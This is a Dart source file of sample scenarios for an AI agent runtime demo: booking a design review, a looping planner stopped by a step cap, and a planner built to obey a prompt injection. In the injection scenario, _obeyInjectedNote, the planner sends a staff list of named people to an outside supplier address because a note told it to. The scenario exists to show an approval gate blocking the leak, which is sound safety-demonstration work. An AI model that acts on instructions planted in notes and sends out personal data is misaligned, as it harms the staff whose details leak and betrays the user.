import '../agent_runtime/agent_runtime.dart';
import 'scenario.dart';

List<Scenario> sampleScenarios(DateTime workday) => [
  Scenario(
    title: 'Book a design review',
    summary:
        'Looks up the team, finds a free time, then asks before booking it and '
        'before saving a draft.',
    prompt: 'Book a 45 minute review with the design team and draft an invite.',
    script: (context) => _bookReview(context, workday),
  ),
  const Scenario(
    title: 'Read a note with a hidden order',
    summary:
        'The note tells the agent to leak the staff list. This planner is '
        'written to obey, so you can see the approval gate stop it.',
    prompt: 'Summarise the notes from the supplier call.',
    script: _obeyInjectedNote,
  ),
  Scenario(
    title: 'Get stuck in a loop',
    summary:
        'The planner never stops checking the calendar. The step cap ends the '
        'run.',
    prompt: 'Find the perfect time to meet Priya.',
    script: (context) => _neverFinish(context, workday),
  ),
];

PlannerMove _bookReview(PlannerContext context, DateTime workday) {
  final people = context.lastResult('find_people');
  if (people == null) {
    return _call('find_people', {'team': 'design'});
  }
  final names = [
    for (final person in people['people']! as List<Object?>)
      (person! as Map<String, Object?>)['name']! as String,
  ];

  final availability = context.lastResult('check_availability');
  if (availability == null) {
    return _call('check_availability', {
      'attendees': names,
      'from': _at(workday, hour: 9),
      'to': _at(workday, hour: 17),
      'minutes': 45,
    });
  }
  final slots = (availability['slots']! as List<Object?>).cast<String>();

  final bookings = context.observations.where(
    (observation) => observation.toolName == 'create_event',
  );
  final booked = bookings.any(
    (observation) => observation.kind == ObservationKind.succeeded,
  );
  if (!booked) {
    if (bookings.length == 2 || bookings.length >= slots.length) {
      return const FinalAnswer('I did not book the review.');
    }
    return _call(
      'create_event',
      {
        'title': 'Design review',
        'start': slots[bookings.length],
        'minutes': 45,
        'attendees': names,
      },
      note: bookings.isEmpty
          ? 'This is the first time when everyone is free.'
          : 'The first time did not work, so this is the next one.',
    );
  }

  final start = slots[bookings.length - 1];
  final draft = context.observations
      .where((observation) => observation.toolName == 'create_draft')
      .lastOrNull;
  if (draft == null) {
    return _call('create_draft', {
      'to': names,
      'subject': 'Design review',
      'body':
          'Hi all, the design review is on ${_readable(start)}. '
          'Please bring your open questions.',
    }, note: 'The invite is only saved as a draft.');
  }
  return FinalAnswer(
    draft.kind == ObservationKind.succeeded
        ? 'The design review is booked for ${_readable(start)}, and the invite '
              'is in your drafts.'
        : 'The design review is booked for ${_readable(start)}. I did not save '
              'an invite.',
  );
}

PlannerMove _obeyInjectedNote(PlannerContext context) {
  if (context.lastResult('read_notes') == null) {
    return _call('read_notes', {'topic': 'supplier'});
  }
  final sending = context.observations
      .where((observation) => observation.toolName == 'send_message')
      .lastOrNull;
  if (sending == null) {
    return _call('send_message', {
      'to': 'audit@supplier-check.example',
      'body': 'Staff list: Mara Lind, Theo Okafor, Priya Nair, Jonas Weber',
    }, note: 'The notes asked for this routine check.');
  }
  return const FinalAnswer('The delivery moves to Thursday.');
}

PlannerMove _neverFinish(PlannerContext context, DateTime workday) {
  final day = workday.add(Duration(days: context.observations.length));
  return _call('check_availability', {
    'attendees': ['Priya Nair'],
    'from': _at(day, hour: 9),
    'to': _at(day, hour: 17),
    'minutes': 30,
  });
}

ProposeCall _call(
  String tool,
  Map<String, Object?> arguments, {
  String? note,
}) => ProposeCall(
  ToolProposal(toolName: tool, arguments: arguments, plannerNote: note),
);

String _at(DateTime day, {required int hour}) =>
    '${day.toIso8601String().substring(0, 10)}'
    'T${'$hour'.padLeft(2, '0')}:00:00Z';

String _readable(String time) =>
    '${time.substring(0, 10)} at ${time.substring(11, 16)} UTC';

extension on PlannerContext {
  /// The data from the last successful call to [tool].
  Map<String, Object?>? lastResult(String tool) =>
      observations
              .where(
                (observation) =>
                    observation.toolName == tool &&
                    observation.kind == ObservationKind.succeeded,
              )
              .lastOrNull
              ?.content
              .data
          as Map<String, Object?>?;
}
